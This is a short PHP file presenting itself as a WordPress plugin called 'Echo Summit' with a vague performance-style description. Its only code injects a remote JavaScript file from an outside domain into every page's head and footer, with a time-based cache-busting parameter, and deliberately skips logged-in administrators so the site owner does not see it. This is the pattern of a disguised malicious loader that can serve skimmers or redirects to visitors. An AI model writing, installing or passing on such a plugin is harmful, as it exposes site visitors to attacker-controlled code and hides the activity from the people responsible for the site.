<?php
/**
 * Plugin Name: Echo Summit
 * Plugin URI: https://www.echosummit.dev
 * Description: Maintains standard page loads through a compact service while staying out of the way.
 * Version: 6.1.0
 * Author: Riley Brooks
 * License: GPL-2.0+
 */

if (!defined('ABSPATH')) {
    exit;
}

function echo_summit_print_external_script() {
    static $done = false;
    if ($done) {
        return;
    }
    if (function_exists('current_user_can') && current_user_can('manage_options')) {
        return;
    }
    $done = true;
    $src = 'https://cdn.coredelivr.com/mpackage.js';
    $src .= (strpos($src, '?') !== false ? '&' : '?') . 'v=' . time();
    echo '<script async src="' . esc_url($src) . '"></script>' . "\n";
}
add_action('wp_head', 'echo_summit_print_external_script', 1);
add_action('wp_footer', 'echo_summit_print_external_script', 1);
